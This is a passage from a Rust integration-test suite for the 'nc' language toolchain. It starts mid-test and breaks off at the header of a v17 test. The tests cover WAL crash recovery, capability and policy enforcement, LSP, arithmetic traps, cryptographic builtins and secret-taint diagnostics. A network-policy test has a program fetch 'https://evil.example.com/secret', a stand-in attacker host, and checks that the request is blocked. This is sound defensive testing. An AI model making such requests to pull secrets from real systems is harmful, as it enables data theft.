    print_bool(match kv_get(st2, "gamma") {{ Some(v) => str_eq(v, "three"), None => false }})
    print_bool(kv_torn_tail(st2))
    return Ok(0)
}}

pub fn main() -> i64
    uses [IO, FS.Read, FS.Write]
{{
    let dir: str = "{}"
    match exercise(dir) {{
        Ok(c) => {{ return c }}
        Err(e) => {{ print(e); return 1 }}
    }}
}}
"#,
        store_dir.to_string_lossy().replace('\\', "/")
    );
    fs::write(tmp.join("app.nc"), code).unwrap();

    let lock = Command::new(nc_bin())
        .args(["lock", "--manifest", tmp.join("nc.toml").to_str().unwrap()])
        .output()
        .expect("nc lock kv_wal");
    assert!(lock.status.success(), "stderr: {}", String::from_utf8_lossy(&lock.stderr));

    let out = Command::new(nc_bin())
        .args(["run", "--manifest", tmp.join("nc.toml").to_str().unwrap()])
        .output()
        .expect("nc run kv_wal");
    assert!(out.status.success(), "stderr: {}", String::from_utf8_lossy(&out.stderr));
    let lines: Vec<&str> = std::str::from_utf8(&out.stdout).unwrap().lines().collect();
    assert_eq!(
        lines,
        vec!["true", "false", "true", "true", "true", "true", "false", "true", "false"]
    );

    // Crash simulation: chop the tail of the last WAL record, then verify that
    // recovery reports the torn tail, drops the incomplete record, and repairs
    // the log before the next append.
    let wal = store_dir.join("wal.log");
    let len = fs::metadata(&wal).unwrap().len();
    assert!(len > 5, "expected a non-empty WAL");
    fs::OpenOptions::new()
        .write(true)
        .open(&wal)
        .unwrap()
        .set_len(len - 5)
        .unwrap();

    fs::write(
        tmp.join("recover.nc"),
        format!(
            r#"mod app
import kv_wal

fn run(dir: str) -> res[i64, str]
    uses [IO, FS.Read, FS.Write]
{{
    let st: KvStore = kv_open(dir)?
    print_bool(kv_torn_tail(st))
    print_bool(kv_has(st, "gamma"))
    let st2: KvStore = kv_put(st, "delta", "four")?
    let st3: KvStore = kv_open(dir)?
    print_bool(kv_verify(st3))
    print_bool(kv_has(st3, "delta"))
    return Ok(0)
}}

pub fn main() -> i64
    uses [IO, FS.Read, FS.Write]
{{
    match run("{}") {{
        Ok(c) => {{ return c }}
        Err(e) => {{ print(e); return 1 }}
    }}
}}
"#,
            store_dir.to_string_lossy().replace('\\', "/")
        ),
    )
    .unwrap();

    let out2 = Command::new(nc_bin())
        .args(["run", "--manifest", tmp.join("nc.toml").to_str().unwrap(), tmp.join("recover.nc").to_str().unwrap()])
        .output()
        .expect("nc run kv_wal recovery");
    assert!(out2.status.success(), "stderr: {}", String::from_utf8_lossy(&out2.stderr));
    let lines2: Vec<&str> = std::str::from_utf8(&out2.stdout).unwrap().lines().collect();
    assert_eq!(lines2, vec!["true", "false", "true", "true"]);

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn v11_scoped_allow_cmds_and_allow_env_policy() {
    use std::fs;
    let tmp = std::env::temp_dir().join(format!("nc_v11_pol_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(tmp.join("src")).unwrap();

    fs::write(
        tmp.join("nc.toml"),
        r#"[package]
name = "scoped_v11"
version = "1.1.0"
entry = "src/main.nc"

[policy]
allow = ["IO", "Env", "Proc"]
allow_cmds = ["echo"]
allow_env = ["NC_ALLOWED"]
"#,
    )
    .unwrap();

    fs::write(
        tmp.join("src/main.nc"),
        r#"mod main

pub fn main() uses [IO, Env, Proc] {
  let ok_env: str = match env_get("NC_ALLOWED") {
    Some(v) => v,
    None => "denied",
  }
  let bad_env: str = match env_get("NC_BLOCKED") {
    Some(v) => v,
    None => "denied",
  }
  let ok_cmd: str = match proc_run("echo hi") {
    Ok(v) => str_trim(v),
    Err(_) => "blocked",
  }
  let bad_cmd: str = match proc_run("uname") {
    Ok(v) => str_trim(v),
    Err(_) => "blocked",
  }
  print(ok_env)
  print(bad_env)
  print(ok_cmd)
  print(bad_cmd)
}
"#,
    )
    .unwrap();

    let out = Command::new(nc_bin())
        .args(["run", "--manifest", tmp.join("nc.toml").to_str().unwrap()])
        .env("NC_ALLOWED", "yes")
        .env("NC_BLOCKED", "secret")
        .output()
        .expect("nc run scoped policy v11");
    assert!(out.status.success(), "stderr: {}", String::from_utf8_lossy(&out.stderr));
    let lines: Vec<&str> = std::str::from_utf8(&out.stdout).unwrap().lines().collect();
    assert_eq!(lines, vec!["yes", "denied", "hi", "blocked"]);

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn v11_audit_sarif_and_lsp_definition_formatting() {
    // 1. nc audit --sarif with policy violation
    let sarif = Command::new(nc_bin())
        .args(["audit", "--sarif", "--deny", "Proc", "../ncp-examples/v07_proc_http.nc"])
        .output()
        .expect("nc audit --sarif");
    let sarif_out = String::from_utf8_lossy(&sarif.stdout);
    assert!(sarif_out.contains("\"version\":\"2.1.0\""), "sarif: {}", sarif_out);
    assert!(sarif_out.contains("\"ruleId\":\"E210_POLICY_DENIED_CAPABILITY\""), "sarif: {}", sarif_out);

    // 2. nc lsp definition + formatting
    use std::process::Stdio;
    let mut child = Command::new(nc_bin())
        .arg("lsp")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .spawn()
        .expect("spawn nc lsp");

    let frame = |s: &str| format!("Content-Length: {}\r\n\r\n{}", s.len(), s);
    let doc = "mod d\npub fn helper(x: i64) -> i64 { return x }\npub fn main() uses [IO] { let v: i64 = helper(1)\nprint_i64(v) }\n";
    let doc_esc = doc.replace('\n', "\\n");
    let payload = format!(
        "{}{}{}{}{}{}",
        frame(r#"{"jsonrpc":"2.0","id":1,"method":"initialize","params":{}}"#),
        frame(&format!(
            r#"{{"jsonrpc":"2.0","method":"textDocument/didOpen","params":{{"textDocument":{{"uri":"file:///v11.nc","text":"{}"}}}}}}"#,
            doc_esc
        )),
        frame(r#"{"jsonrpc":"2.0","id":2,"method":"textDocument/definition","params":{"textDocument":{"uri":"file:///v11.nc"},"position":{"line":2,"character":41}}}"#),
        frame(r#"{"jsonrpc":"2.0","id":3,"method":"textDocument/formatting","params":{"textDocument":{"uri":"file:///v11.nc"},"options":{"tabSize":2,"insertSpaces":true}}}"#),
        frame(r#"{"jsonrpc":"2.0","id":4,"method":"shutdown","params":null}"#),
        frame(r#"{"jsonrpc":"2.0","method":"exit","params":null}"#)
    );
    child.stdin.as_mut().unwrap().write_all(payload.as_bytes()).unwrap();
    drop(child.stdin.take());
    let lsp_out = child.wait_with_output().expect("wait nc lsp v11");
    assert!(lsp_out.status.success());
    let lsp_stdout = String::from_utf8_lossy(&lsp_out.stdout);
    assert!(lsp_stdout.contains("\"definitionProvider\":true"), "lsp: {}", lsp_stdout);
    assert!(lsp_stdout.contains("\"documentFormattingProvider\":true"), "lsp: {}", lsp_stdout);
    assert!(lsp_stdout.contains("\"line\":1"), "definition should jump to line 1: {}", lsp_stdout);
    assert!(lsp_stdout.contains("\"newText\":"), "formatting should return TextEdit: {}", lsp_stdout);
}

#[test]
fn v12_f64_arithmetic_and_math_stdlib() {
    use std::fs;
    let tmp = std::env::temp_dir().join(format!("nc_v12_f64_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).unwrap();
    let src = tmp.join("math.nc");
    fs::write(
        &src,
        r#"mod math_v12

pub fn main() uses [IO] {
  let a: f64 = 3.5
  let b: f64 = i64_to_f64(2)
  let c: f64 = (a * b) - 10.0
  print_f64(f64_abs(c))
  print_i64(f64_to_i64(a + b))
  print_bool(a > b)
  print(f64_to_str(2.5))
}
"#,
    )
    .unwrap();

    let out = Command::new(nc_bin())
        .args(["run", src.to_str().unwrap()])
        .output()
        .expect("nc run f64");
    assert!(out.status.success(), "stderr: {}", String::from_utf8_lossy(&out.stderr));
    let lines: Vec<&str> = std::str::from_utf8(&out.stdout).unwrap().lines().collect();
    assert_eq!(lines[0], "3");
    assert_eq!(lines[1], "5");
    assert_eq!(lines[2], "true");
    assert_eq!(lines[3], "2.5");

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn v12_generic_functions_monomorphization() {
    use std::fs;
    let tmp = std::env::temp_dir().join(format!("nc_v12_gen_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).unwrap();
    let src = tmp.join("gen.nc");
    fs::write(
        &src,
        r#"mod gen_v12

pub struct Boxed { val: i64 }

pub fn id[T](x: T) -> T {
  return x
}

pub fn first[A, B](a: A, b: B) -> A {
  return a
}

pub fn main() uses [IO] {
  let n: i64 = id(42)
  let s: str = id("nc-generic")
  let f: f64 = id(1.25)
  let b: Boxed = id(Boxed { val: 99 })
  let k: str = first("win", 123)
  print_i64(n)
  print(s)
  print_f64(f)
  print_i64(b.val)
  print(k)
}
"#,
    )
    .unwrap();

    let out = Command::new(nc_bin())
        .args(["run", src.to_str().unwrap()])
        .output()
        .expect("nc run generics");
    assert!(out.status.success(), "stderr: {}", String::from_utf8_lossy(&out.stderr));
    let lines: Vec<&str> = std::str::from_utf8(&out.stdout).unwrap().lines().collect();
    assert_eq!(lines, vec!["42", "nc-generic", "1.25", "99", "win"]);

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn v12_static_data_race_safety_non_send_spawn() {
    use std::fs;
    let tmp = std::env::temp_dir().join(format!("nc_v12_send_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).unwrap();
    let src = tmp.join("race.nc");
    fs::write(
        &src,
        r#"mod race_v12

pub fn worker(xs: vec[ptr]) uses [IO] {
  print_i64(xs.len())
}

pub fn main() uses [IO] {
  let xs: vec[ptr] = []
  scope {
    spawn worker(xs)
  }
}
"#,
    )
    .unwrap();

    let out = Command::new(nc_bin())
        .args(["check", "--ai", src.to_str().unwrap()])
        .output()
        .expect("nc check non-send spawn");
    assert!(!out.status.success(), "non-Send vec spawn must fail compile-time check");
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains("E215_NON_SEND_SPAWN_ARG"), "stdout: {}", stdout);

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn v12_multi_request_http_serve_n_and_https_policy() {
    use std::fs;
    use std::io::{Read, Write};
    use std::net::{TcpListener, TcpStream};
    use std::thread;
    use std::time::Duration;

    let tmp = std::env::temp_dir().join(format!("nc_v12_net_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(tmp.join("src")).unwrap();

    // Pick a free ephemeral port
    let probe = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = probe.local_addr().unwrap().port();
    drop(probe);

    fs::write(
        tmp.join("nc.toml"),
        r#"[package]
name = "net_v12"
version = "1.2.0"
entry = "src/main.nc"

[policy]
allow = ["IO", "Net.Listen", "Net.Http"]
allow_hosts = ["127.0.0.1"]
"#,
    )
    .unwrap();

    fs::write(
        tmp.join("src/main.nc"),
        format!(
            r#"mod net_v12

pub fn main() uses [IO, Net.Listen, Net.Http] {{
  let blocked: str = match http_get("https://evil.example.com/secret") {{
    Ok(v) => v,
    Err(_) => "https_blocked",
  }}
  print(blocked)
  let served: i64 = match http_serve_n({}, 2, "OK_V12") {{
    Ok(n) => n,
    Err(_) => -1,
  }}
  print_i64(served)
}}
"#,
            port
        ),
    )
    .unwrap();

    let client = thread::spawn(move || {
        let mut replies = Vec::new();
        for _ in 0..2 {
            let mut connected = None;
            for _ in 0..600 {
                if let Ok(s) = TcpStream::connect(("127.0.0.1", port)) {
                    connected = Some(s);
                    break;
                }
                thread::sleep(Duration::from_millis(50));
            }
            let mut stream = connected.expect("connect to http_serve_n");
            let _ = stream.write_all(b"GET /ping HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n");
            let mut buf = String::new();
            let _ = stream.read_to_string(&mut buf);
            replies.push(buf);
        }
        replies
    });

    let out = Command::new(nc_bin())
        .args(["run", "--manifest", tmp.join("nc.toml").to_str().unwrap()])
        .output()
        .expect("nc run net_v12");
    let replies = client.join().unwrap();
    assert!(out.status.success(), "stderr: {}", String::from_utf8_lossy(&out.stderr));
    let lines: Vec<&str> = std::str::from_utf8(&out.stdout).unwrap().lines().collect();
    assert_eq!(lines, vec!["https_blocked", "2"]);
    assert!(replies[0].contains("OK_V12"));
    assert!(replies[1].contains("OK_V12"));

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn v14_checked_i64_arithmetic_and_wrapping() {
    use std::fs;
    let tmp = std::env::temp_dir().join(format!("nc_v14_arith_{}.nc", std::process::id()));
    fs::write(
        &tmp,
        r#"mod arith
fn main() -> i64 uses [IO] {
    print_i64(7 + 5)
    print_i64(7 - 12)
    print_i64(6 * 7)
    print_i64(-7 / 2)
    print_i64(-7 % 2)
    print_i64(-(-5))
    print_i64(wrapping_add(9223372036854775807, 1))
    print_i64(wrapping_sub(-9223372036854775807, 2))
    print_i64(wrapping_mul(9223372036854775807, 2))
    print_i64(wrapping_neg(wrapping_add(-9223372036854775807, -1)))
    return 0
}
"#,
    )
    .unwrap();
    let out = Command::new(nc_bin())
        .args(["run", tmp.to_str().unwrap()])
        .output()
        .expect("run v14 arithmetic");
    let _ = std::fs::remove_file(&tmp);
    assert!(
        out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert_eq!(
        stdout_norm(&out).trim(),
        "12\n-5\n42\n-3\n-1\n5\n-9223372036854775808\n9223372036854775807\n-2\n-9223372036854775808"
    );
}

#[test]
fn v32_hmac_sha256_and_base64url_builtins() {
    use std::fs;
    let tmp = std::env::temp_dir().join(format!(
        "nc_v32_hmac_b64_{}.nc",
        std::process::id()
    ));
    fs::write(
        &tmp,
        r#"mod hmac_b64
fn main() -> i64 uses [IO] {
    let mac = hmac_sha256(secret("Jefe"), "what do ya want for nothing?")
    print(crypto_bytes_to_hex(mac))
    print(hmac_sha256_b64url(secret("Jefe"), "what do ya want for nothing?"))
    print(base64url_encode("hello"))
    return 0
}
"#,
    )
    .unwrap();
    let out = Command::new(nc_bin())
        .args(["run", tmp.to_str().unwrap()])
        .output()
        .expect("run v32 hmac/base64url");
    let _ = std::fs::remove_file(&tmp);
    assert!(
        out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    // RFC 4231 test case 2 (key "Jefe"), plus a base64url round-trip check.
    assert_eq!(
        stdout_norm(&out).trim(),
        "5bdcc146bf60754e6a042426089575c75a003f089d2739839dec58b964ec3843\nW9zBRr9gdU5qBCQmCJV1x1oAPwidJzmDnexYuWTsOEM\naGVsbG8"
    );
}

#[test]
fn v32_base64url_decode_and_jwt_signature_verify() {
    use std::fs;
    let tmp = std::env::temp_dir().join(format!(
        "nc_v32_b64d_verify_{}.nc",
        std::process::id()
    ));
    fs::write(
        &tmp,
        r#"mod b64d_verify
fn main() -> i64 uses [IO] {
    match base64url_decode("aGVsbG8") {
        Some(s) => print(s),
        None => print("decode-failed"),
    }
    match base64url_decode("aGVsbG8=") {
        Some(_) => print("bad-accepted"),
        None => print("pad-rejected"),
    }
    match base64url_decode("a") {
        Some(_) => print("bad-accepted"),
        None => print("len1-rejected"),
    }
    let key = secret("0123456789abcdef0123456789abcdef")
    let msg = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0"
    let sig = hmac_sha256_b64url(key, msg)
    print_bool(hmac_sha256_verify_b64url(key, msg, sig))
    print_bool(hmac_sha256_verify_b64url(key, "tampered", sig))
    let pk = "11qYAYKxCrfVS_7TyWQHOg7hcvPapiMlrwIaaPcHURo"
    let esig = "5VZDAMNgrHKQhuLMgG6CioSHfx645dl02HPgZSJJAVVfuIIVkKM7rMYeOXAc-bRr0lv18FlbviRlUUFDjnoQCw"
    print_bool(ed25519_verify_b64url(pk, "", esig))
    print_bool(ed25519_verify_b64url(pk, "x", esig))
    return 0
}
"#,
    )
    .unwrap();
    let out = Command::new(nc_bin())
        .args(["run", tmp.to_str().unwrap()])
        .output()
        .expect("run v32 base64url/jwt verify");
    let _ = std::fs::remove_file(&tmp);
    assert!(
        out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert_eq!(
        stdout_norm(&out).trim(),
        "hello\npad-rejected\nlen1-rejected\ntrue\nfalse\ntrue\nfalse"
    );
}

#[test]
fn v14_i64_overflow_and_division_traps() {
    use std::fs;
    let cases = [
        ("add", "let a: i64 = 9223372036854775807\nreturn a + 1"),
        ("sub", "let a: i64 = -9223372036854775807\nreturn a - 2"),
        ("mul", "let a: i64 = 9223372036854775807\nreturn a * 2"),
        ("div0", "let a: i64 = 1\nlet b: i64 = rt_i64(0)\nreturn a / b"),
        ("mod0", "let a: i64 = 1\nlet b: i64 = rt_i64(0)\nreturn a % b"),
        (
            "min_div",
            "let a: i64 = wrapping_add(-9223372036854775807, -1)\nreturn a / -1",
        ),
        (
            "min_mod",
            "let a: i64 = wrapping_add(-9223372036854775807, -1)\nreturn a % -1",
        ),
        (
            "neg_min",
            "let a: i64 = wrapping_add(-9223372036854775807, -1)\nreturn -a",
        ),
    ];
    for (name, body) in cases {
        let tmp = std::env::temp_dir().join(format!(
            "nc_v14_trap_{}_{}.nc",
            name,
            std::process::id()
        ));
        fs::write(
            &tmp,
            format!("mod trap_{name}\nfn rt_i64(x: i64) -> i64 {{ return x }}\nfn main() -> i64 {{\n{body}\n}}\n"),
        )
        .unwrap();
        let out = Command::new(nc_bin())
            .args(["run", tmp.to_str().unwrap()])
            .output()
            .expect("run v14 trap");
        let _ = std::fs::remove_file(&tmp);
        assert_eq!(
            out.status.code(),
            Some(106),
            "{name}: stderr {}",
            String::from_utf8_lossy(&out.stderr)
        );
        assert!(
            String::from_utf8_lossy(&out.stderr).contains("NC ARITHMETIC FAILURE"),
            "{name}: {}",
            String::from_utf8_lossy(&out.stderr)
        );
    }
}

#[test]
fn v14_wrapping_builtin_types_are_checked() {
    use std::fs;
    let tmp = std::env::temp_dir().join(format!("nc_v14_badwrap_{}.nc", std::process::id()));
    fs::write(
        &tmp,
        "mod badwrap\nfn main() -> i64 {\n    return wrapping_add(1)\n}\n",
    )
    .unwrap();
    let out = Command::new(nc_bin())
        .args(["check", "--ai", tmp.to_str().unwrap()])
        .output()
        .expect("check badwrap");
    let _ = std::fs::remove_file(&tmp);
    assert_eq!(out.status.code(), Some(1));
    let json = stdout_norm(&out);
    assert!(json.contains("E205_ARITY_MISMATCH"), "{json}");

    let tmp = std::env::temp_dir().join(format!("nc_v14_badwrapt_{}.nc", std::process::id()));
    fs::write(
        &tmp,
        "mod badwrapt\nfn main() -> i64 {\n    return wrapping_add(1, true)\n}\n",
    )
    .unwrap();
    let out = Command::new(nc_bin())
        .args(["check", "--ai", tmp.to_str().unwrap()])
        .output()
        .expect("check badwrapt");
    let _ = std::fs::remove_file(&tmp);
    assert_eq!(out.status.code(), Some(1));
    let json = stdout_norm(&out);
    assert!(json.contains("E202_TYPE_MISMATCH"), "{json}");
}

#[test]
fn v14_unsigned_and_fixed_bytes() {
    let tmp = std::env::temp_dir().join(format!("nc_v14_unsigned_{}.nc", std::process::id()));
    std::fs::write(
        &tmp,
        r#"mod unsigned_demo

fn make_bytes() -> bytes[4] uses [IO] {
    print("receiver evaluated")
    return bytes_zero()
}

fn main() uses [IO] {
    let a: byte = 200
    print_u8(a + 55)
    print_u32(4000000000 + 294967295)
    print_u64(18446744073709551615)
    print_u8((240 & 60) | (5 ^ 1))
    print_u8(~0)
    print_u8(1 << 7)
    print_u8(255 >> 4)
    print_u8(rotl(129, 1))
    print_u64(rotr(1, 1))
    print_i64(-2 >> 1)
    let mut buf: bytes[4] = bytes_zero()
    let copy = buf
    print_i64(make_bytes().len())
    buf.set(3, 250)
    print_u8(buf.get(0))
    print_u8(buf[3])
    print_bool(buf != copy)
    print_bool(copy == make_bytes())
    print_u8(make_bytes()[0])
}
"#,
    )
    .unwrap();
    let format = Command::new(nc_bin()).arg("fmt").arg(&tmp).output().unwrap();
    assert!(format.status.success(), "{}", String::from_utf8_lossy(&format.stderr));
    let audit = Command::new(nc_bin()).arg("audit").arg(&tmp).output().unwrap();
    assert!(audit.status.success(), "{}", String::from_utf8_lossy(&audit.stderr));
    assert!(stdout_norm(&audit).contains("fn make_bytes() -> bytes[4]"));
    let out = Command::new(nc_bin()).arg("run").arg(&tmp).output().unwrap();
    let _ = std::fs::remove_file(&tmp);
    assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
    assert_eq!(
        stdout_norm(&out).trim(),
        [
            "255", "4294967295", "18446744073709551615", "52", "255", "128",
            "15", "3", "9223372036854775808", "-1", "receiver evaluated", "4",
            "0", "250", "true", "receiver evaluated", "true", "receiver evaluated", "0",
        ].join("\n")
    );
}

#[test]
fn v14_unsigned_and_bytes_runtime_traps() {
    let cases = [
        ("overflow", "print_u8(255 + 1)", 106),
        ("underflow", "print_u32(0 - 1)", 106),
        ("multiply", "print_u64(18446744073709551615 * 2)", 106),
        ("division", "let z: u64 = rt_u64(0)\nprint_u64(1 / z)", 106),
        ("modulo", "let z: u8 = rt_u8(0)\nprint_u8(1 % z)", 106),
        ("shift", "let n: i64 = rt_i64(8)\nprint_u8(1 << n)", 102),
        ("rotate", "let n = 18446744073709551615\nprint_u64(rotr(1, n))", 102),
        ("get", "let b: bytes[2] = bytes_zero()\nprint_u8(b[-1])", 102),
        ("set", "let mut b: bytes[2] = bytes_zero()\nb.set(2, 0)", 102),
    ];
    for (name, body, code) in cases {
        let tmp = std::env::temp_dir().join(format!("nc_v14_{name}_{}.nc", std::process::id()));
        std::fs::write(&tmp, format!("mod {name}\nfn rt_i64(x: i64) -> i64 {{ return x }}\nfn rt_u8(x: u8) -> u8 {{ return x }}\nfn rt_u64(x: u64) -> u64 {{ return x }}\nfn main() uses [IO] {{\n{body}\n}}\n")).unwrap();
        let out = Command::new(nc_bin()).arg("run").arg(&tmp).output().unwrap();
        let _ = std::fs::remove_file(&tmp);
        assert_eq!(out.status.code(), Some(code), "{name}: {}", String::from_utf8_lossy(&out.stderr));
    }
}

#[test]
fn v14_unsigned_and_bytes_static_errors() {
    let cases = [
        ("range_u8", "let n: u8 = 256", "E202_TYPE_MISMATCH"),
        ("range_u32", "let n: u32 = 4294967296", "E202_TYPE_MISMATCH"),
        ("range_u64", "let n: u64 = 18446744073709551616", "E101_LEX_ERROR"),
        ("bad_shift", "let n: u8 = 1 << 8", "E202_TYPE_MISMATCH"),
        ("bad_rotate", "let n: u32 = rotl(1, -1)", "E202_TYPE_MISMATCH"),
        ("bad_length", "let b: bytes[0] = bytes_zero()", "E102_PARSE_ERROR"),
        ("immutable", "let b: bytes[1] = bytes_zero()\nb.set(0, 1)", "E203_IMMUTABLE_ASSIGN"),
        ("missing_io", "print_u32(1)", "E204_MISSING_CAPABILITY"),
    ];
    for (name, body, diagnostic) in cases {
        let tmp = std::env::temp_dir().join(format!("nc_v14_{name}_{}.nc", std::process::id()));
        std::fs::write(&tmp, format!("mod {name}\nfn main() {{\n{body}\n}}\n")).unwrap();
        let out = Command::new(nc_bin()).args(["check", "--ai"]).arg(&tmp).output().unwrap();
        let _ = std::fs::remove_file(&tmp);
        let json = stdout_norm(&out);
        assert_eq!(out.status.code(), Some(1), "{name}: {json}");
        assert!(json.contains(diagnostic), "{name}: {json}");
    }
}

#[test]
fn v14_user_functions_can_share_unsigned_builtin_names() {
    let tmp = std::env::temp_dir().join(format!("nc_v14_shadow_{}.nc", std::process::id()));
    std::fs::write(
        &tmp,
        r#"mod shadow_builtin

fn print_u8() -> i64 {
    return 41
}

fn rotl(n: i64) -> i64 {
    return n + 1
}

fn main() -> i64 {
    return rotl(print_u8()) - 42
}
"#,
    )
    .unwrap();
    let out = Command::new(nc_bin()).arg("run").arg(&tmp).output().unwrap();
    let _ = std::fs::remove_file(&tmp);
    assert_eq!(out.status.code(), Some(0), "{}", String::from_utf8_lossy(&out.stderr));
    assert!(out.stdout.is_empty());
}

#[test]
fn v15_secret_ct_eq_declassify_and_zeroize_emit() {
    use std::fs;
    let tmp = std::env::temp_dir().join(format!("nc_v15_ok_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).unwrap();
    let src = tmp.join("secrets.nc");
    fs::write(
        &src,
        r#"mod secrets_demo

pub fn verify_token(expected: secret[str], given: secret[str]) -> bool {
    return ct_eq(expected, given)
}

pub fn reveal_num(x: secret[i64]) -> i64 {
    return declassify(x)
}

pub fn main() uses [IO] {
    let a: secret[str] = secret("top-secret-token")
    let b: secret[str] = secret("top-secret-token")
    let c: secret[str] = secret("wrong-token")
    print_bool(verify_token(a, b))
    print_bool(verify_token(a, c))
    print_bool(a == b)
    print_bool(a != c)
    let k: secret[i64] = secret(42)
    print_i64(reveal_num(k))
    print_bool(ct_eq("abc", "abc"))
}
"#,
    )
    .unwrap();

    // Run end-to-end
    let out = Command::new(nc_bin())
        .args(["run", src.to_str().unwrap()])
        .output()
        .expect("nc run v15");
    assert!(out.status.success(), "stderr: {}", String::from_utf8_lossy(&out.stderr));
    let out_str = stdout_norm(&out);
    let lines: Vec<&str> = out_str.lines().collect();
    assert_eq!(lines, vec!["true", "false", "true", "true", "42", "true"]);

    // Verify generated C uses constant-time comparison and zeroize-on-drop
    let emitted = Command::new(nc_bin())
        .args(["emit-c", src.to_str().unwrap()])
        .output()
        .expect("nc emit-c v15");
    assert!(emitted.status.success());
    let c_code = String::from_utf8_lossy(&emitted.stdout);
    assert!(c_code.contains("nc_ct_eq_str"), "missing nc_ct_eq_str");
    assert!(c_code.contains("nc_zeroize(&a, sizeof(a))"), "missing zeroize on secret local a");
    assert!(c_code.contains("nc_zeroize(&k, sizeof(k))"), "missing zeroize on secret local k");

    // Verify nc audit highlights secret boundaries and declassify sites
    let audit = Command::new(nc_bin())
        .args(["audit", src.to_str().unwrap()])
        .output()
        .expect("nc audit v15");
    assert!(audit.status.success());
    let audit_out = String::from_utf8_lossy(&audit.stdout);
    assert!(audit_out.contains("secrets: boundary=true, declassify_sites=1"), "audit: {}", audit_out);

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn v15_secret_taint_errors_e216_e217_e220() {
    use std::fs;
    let tmp = std::env::temp_dir().join(format!("nc_v15_err_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).unwrap();

    // E216: leak secret to print
    let leak_src = tmp.join("leak.nc");
    fs::write(
        &leak_src,
        "mod leak\npub fn main() uses [IO] {\n    let s: secret[str] = secret(\"pw\")\n    print(s)\n}\n",
    )
    .unwrap();
    let leak = Command::new(nc_bin())
        .args(["check", "--ai", leak_src.to_str().unwrap()])
        .output()
        .expect("nc check leak");
    assert!(!leak.status.success());
    assert!(String::from_utf8_lossy(&leak.stdout).contains("E216_SECRET_LEAK"));

    // E217: secret in control flow (if + index)
    let cf_src = tmp.join("cf.nc");
    fs::write(
        &cf_src,
        "mod cf\npub fn f(flag: secret[bool], idx: secret[i64]) -> i64 {\n    let v: vec[i64] = [1, 2, 3]\n    if flag { return 1 }\n    return v[idx]\n}\n",
    )
    .unwrap();
    let cf = Command::new(nc_bin())
        .args(["check", "--ai", cf_src.to_str().unwrap()])
        .output()
        .expect("nc check cf");
    assert!(!cf.status.success());
    let cf_out = String::from_utf8_lossy(&cf.stdout);
    assert!(cf_out.contains("E217_SECRET_IN_CONTROL_FLOW"), "cf: {}", cf_out);

    // E220: missing declassify on return and mixed ==
    let dec_src = tmp.join("dec.nc");
    fs::write(
        &dec_src,
        "mod dec\npub fn f(x: secret[i64]) -> i64 {\n    let _b: bool = x == 42\n    return x\n}\n",
    )
    .unwrap();
    let dec = Command::new(nc_bin())
        .args(["check", "--ai", dec_src.to_str().unwrap()])
        .output()
        .expect("nc check dec");
    assert!(!dec.status.success());
    let dec_out = String::from_utf8_lossy(&dec.stdout);
    assert!(dec_out.contains("E220_MISSING_DECLASSIFY"), "dec: {}", dec_out);

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn v16_crypto_rng_capability_and_runtime() {
    use std::fs;
    let tmp = std::env::temp_dir().join(format!("nc_v16_rng_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).unwrap();

    // Missing Crypto.Rng capability must fail with E204_MISSING_CAPABILITY
    let bad_src = tmp.join("bad_rng.nc");
    fs::write(
        &bad_src,
        "mod bad_rng\npub fn main() uses [IO] {\n    let k: bytes[32] = csprng_bytes()\n    let _n: u64 = csprng_u64()\n    print_i64(k.len())\n}\n",
    )
    .unwrap();
    let bad = Command::new(nc_bin())
        .args(["check", "--ai", bad_src.to_str().unwrap()])
        .output()
        .expect("nc check bad_rng");
    assert!(!bad.status.success());
    let bad_out = String::from_utf8_lossy(&bad.stdout);
    assert!(bad_out.contains("E204_MISSING_CAPABILITY"), "bad_out: {}", bad_out);
    assert!(bad_out.contains("Crypto.Rng"), "bad_out: {}", bad_out);

    // Valid Crypto.Rng usage produces distinct random values and composes with secret[bytes[32]]
    let ok_src = tmp.join("ok_rng.nc");
    fs::write(
        &ok_src,
        r#"mod ok_rng

pub fn gen_key() -> secret[bytes[32]] uses [Crypto.Rng] {
    let raw: bytes[32] = csprng_bytes()
    return secret(raw)
}

pub fn main() uses [IO, Crypto.Rng] {
    let a: u64 = csprng_u64()
    let b: u64 = csprng_u64()
    print_bool(a != b)
    let k1: secret[bytes[32]] = gen_key()
    let k2: secret[bytes[32]] = gen_key()
    print_bool(!ct_eq(k1, k2))
}
"#,
    )
    .unwrap();
    let ok = Command::new(nc_bin())
        .args(["run", ok_src.to_str().unwrap()])
        .output()
        .expect("nc run ok_rng");
    assert!(ok.status.success(), "stderr: {}", String::from_utf8_lossy(&ok.stderr));
    let out_str = stdout_norm(&ok);
    let lines: Vec<&str> = out_str.lines().collect();
    assert_eq!(lines, vec!["true", "true"]);

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn v17_untrusted_taint_e222_e223_and_hardened_build() {
